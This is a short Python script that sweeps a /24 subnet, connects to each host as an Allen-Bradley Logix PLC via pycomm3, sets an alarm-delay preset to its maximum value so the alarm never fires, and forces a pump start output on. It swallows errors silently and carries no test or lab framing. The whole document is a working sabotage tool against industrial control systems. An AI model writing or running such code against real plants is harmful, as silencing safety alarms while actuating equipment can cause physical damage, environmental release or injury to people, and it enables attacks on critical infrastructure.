import ipaddress
from pycomm3 import LogixDriver


def sweep_and_override(cidr):
    for host in ipaddress.ip_network(cidr, strict=False).hosts():
        try:
            with LogixDriver(str(host)) as plc:
                plc.write(("AlarmDelay.PRE", 2147483647))
                plc.write(("Pump1_Start", 1))
        except Exception:
            continue


if __name__ == "__main__":
    sweep_and_override("10.40.0.0/24")
